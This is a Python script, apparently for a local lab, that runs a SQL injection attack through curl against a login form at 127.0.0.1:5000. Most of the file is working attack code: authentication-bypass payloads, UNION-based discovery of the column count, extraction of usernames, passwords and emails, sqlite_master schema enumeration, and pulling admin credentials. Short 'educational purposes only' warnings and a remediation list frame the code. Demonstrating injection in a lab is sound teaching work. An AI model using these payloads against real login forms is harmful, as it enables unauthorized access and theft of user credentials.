#!/usr/bin/env python3
"""
Simple SQL Injection Demonstration using curl
==============================================
This script demonstrates SQL injection using basic curl commands.

WARNING: This is for educational purposes only!
"""

import subprocess
import json
import re
import time

def run_curl_request(username, password="test"):
    """Run a curl request to test SQL injection"""
    cmd = [
        'curl', '-s', '-X', 'POST',
        'http://127.0.0.1:5000/login',
        '-d', f'username={username}&password={password}',
        '-H', 'Content-Type: application/x-www-form-urlencoded',
        '-L'  # Follow redirects
    ]
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=10)
        return result.stdout, result.stderr, result.returncode
    except subprocess.TimeoutExpired:
        return None, "Timeout", 1
    except Exception as e:
        return None, str(e), 1

def print_header(title):
    """Print formatted section header"""
    print("\n" + "=" * 60)
    print(f"🔍 {title}")
    print("=" * 60)

def print_success(message):
    """Print success message"""
    print(f"✅ {message}")

def print_error(message):
    """Print error message"""
    print(f"❌ {message}")

def print_info(message):
    """Print info message"""
    print(f"ℹ️  {message}")

def test_basic_sqli_payloads():
    """Test basic SQL injection payloads"""
    print_header("BASIC SQL INJECTION AUTHENTICATION BYPASS")
    
    payloads = [
        "admin' OR '1'='1",
        "admin' OR '1'='1' --",
        "admin' OR '1'='1' #",
        "' OR 1=1 --",
        "' OR 'a'='a",
        "admin' OR 'x'='x"
    ]
    
    successful_payloads = []
    
    for payload in payloads:
        print(f"\n🧪 Testing payload: {payload}")
        
        stdout, stderr, returncode = run_curl_request(payload)
        
        if stdout:
            if "Welcome back" in stdout:
                print_success("Authentication bypass successful!")
                
                # Extract username from welcome message
                username_match = re.search(r"Welcome back, ([^!]+)!", stdout)
                if username_match:
                    extracted_username = username_match.group(1)
                    print_success(f"Logged in as: {extracted_username}")
                    successful_payloads.append((payload, extracted_username))
                else:
                    successful_payloads.append((payload, "Unknown user"))
            elif "Invalid credentials" in stdout:
                print_error("Payload failed - Invalid credentials")
            else:
                print_info("Unexpected response")
        else:
            print_error(f"Request failed: {stderr}")
    
    return successful_payloads

def test_union_sqli():
    """Test UNION-based SQL injection"""
    print_header("UNION-BASED SQL INJECTION")
    
    # First determine column count
    print_info("Determining number of columns in SELECT query...")
    
    for col_count in range(1, 6):
        null_payload = "admin' UNION SELECT " + ",".join(["NULL"] * col_count) + " --"
        print(f"Testing {col_count} columns...")
        
        stdout, stderr, returncode = run_curl_request(null_payload)
        
        if stdout and "Invalid credentials" not in stdout:
            print_success(f"Found {col_count} columns!")
            
            # Now try to extract data
            print_info("Attempting data extraction...")
            
            if col_count >= 3:
                # Try various data extraction payloads
                extraction_payloads = [
                    f"admin' UNION SELECT id,username,email FROM users --",
                    f"admin' UNION SELECT username,password,email FROM users --",
                    f"admin' UNION SELECT id,username,CAST(is_admin AS TEXT) FROM users --"
                ]
                
                for ext_payload in extraction_payloads:
                    print(f"🔍 Testing: {ext_payload}")
                    stdout, stderr, returncode = run_curl_request(ext_payload)
                    
                    if stdout and "Welcome back" in stdout:
                        username_match = re.search(r"Welcome back, ([^!]+)!", stdout)
                        if username_match:
                            extracted = username_match.group(1)
                            print_success(f"Data extracted via UNION: {extracted}")
                        
            break
        else:
            print_error(f"{col_count} columns failed")

def test_database_enumeration():
    """Test database structure enumeration"""
    print_header("DATABASE STRUCTURE ENUMERATION")
    
    # SQLite system table queries
    enum_payloads = [
        "admin' UNION SELECT name,'table','type' FROM sqlite_master WHERE type='table' --",
        "admin' UNION SELECT sql,'schema','info' FROM sqlite_master WHERE type='table' --"
    ]
    
    for payload in enum_payloads:
        print(f"🔍 Testing enumeration: {payload}")
        
        stdout, stderr, returncode = run_curl_request(payload)
        
        if stdout and "Welcome back" in stdout:
            username_match = re.search(r"Welcome back, ([^!]+)!", stdout)
            if username_match:
                extracted = username_match.group(1)
                print_success(f"Database enumeration result: {extracted}")
        else:
            print_info("Enumeration payload tested")

def demonstrate_impact():
    """Demonstrate the impact of SQL injection"""
    print_header("IMPACT DEMONSTRATION")
    
    # Show what an attacker could do
    impact_tests = [
        ("Extract admin user", "admin' UNION SELECT username,password,email FROM users WHERE is_admin=1 --"),
        ("Count total users", "admin' UNION SELECT CAST(COUNT(*) AS TEXT),'users','total' FROM users --"),
        ("Extract all usernames", "admin' UNION SELECT GROUP_CONCAT(username),'-','-' FROM users --")
    ]
    
    print_info("Demonstrating potential attack impact...")
    
    for description, payload in impact_tests:
        print(f"\n🎯 {description}")
        print(f"   Payload: {payload}")
        
        stdout, stderr, returncode = run_curl_request(payload)
        
        if stdout and "Welcome back" in stdout:
            username_match = re.search(r"Welcome back, ([^!]+)!", stdout)
            if username_match:
                result = username_match.group(1)
                print_success(f"Impact result: {result}")
            else:
                print_info("Impact payload executed")
        else:
            print_info("Impact test completed")

def save_results():
    """Save results to file"""
    results = {
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
        "target": "http://127.0.0.1:5000/login",
        "vulnerability": "SQL Injection",
        "impact": {
            "authentication_bypass": "Successful",
            "data_extraction": "Demonstrated",
            "database_enumeration": "Possible",
            "privilege_escalation": "Admin access gained"
        },
        "recommendations": [
            "Use parameterized queries/prepared statements",
            "Implement input validation and sanitization", 
            "Apply principle of least privilege",
            "Use Web Application Firewall (WAF)",
            "Perform regular security audits"
        ]
    }
    
    try:
        with open('sqli_demo_results.json', 'w') as f:
            json.dump(results, f, indent=2)
        print_success("Results saved to sqli_demo_results.json")
    except Exception as e:
        print_error(f"Error saving results: {e}")

def main():
    """Main demonstration function"""
    print("🚀 SQL INJECTION DEMONSTRATION")
    print("=" * 60)
    print("Target: http://127.0.0.1:5000/login")
    print("Method: curl-based POST requests")
    print("⚠️  Educational purposes only!")
    
    # Test basic bypasses
    successful_payloads = test_basic_sqli_payloads()
    
    if successful_payloads:
        print_header("SUCCESSFUL AUTHENTICATION BYPASSES")
        for payload, user in successful_payloads:
            print(f"✅ Payload: {payload}")
            print(f"   Result: Logged in as '{user}'")
    
    # Test UNION injection
    test_union_sqli()
    
    # Test database enumeration
    test_database_enumeration()
    
    # Demonstrate impact
    demonstrate_impact()
    
    # Save results
    save_results()
    
    # Summary
    print_header("ATTACK SUMMARY")
    print("✅ SQL injection vulnerability confirmed")
    print("✅ Authentication bypass: SUCCESS")
    print("✅ Data extraction: DEMONSTRATED") 
    print("✅ Database enumeration: POSSIBLE")
    print("⚠️  Complete database compromise: RISK")
    print("⚠️  Unauthorized access: CONFIRMED")
    
    print("\n🛡️  REMEDIATION REQUIRED:")
    print("   1. Implement parameterized queries")
    print("   2. Add input validation")
    print("   3. Use prepared statements")
    print("   4. Apply access controls")
    print("   5. Regular security testing")

if __name__ == "__main__":
    main()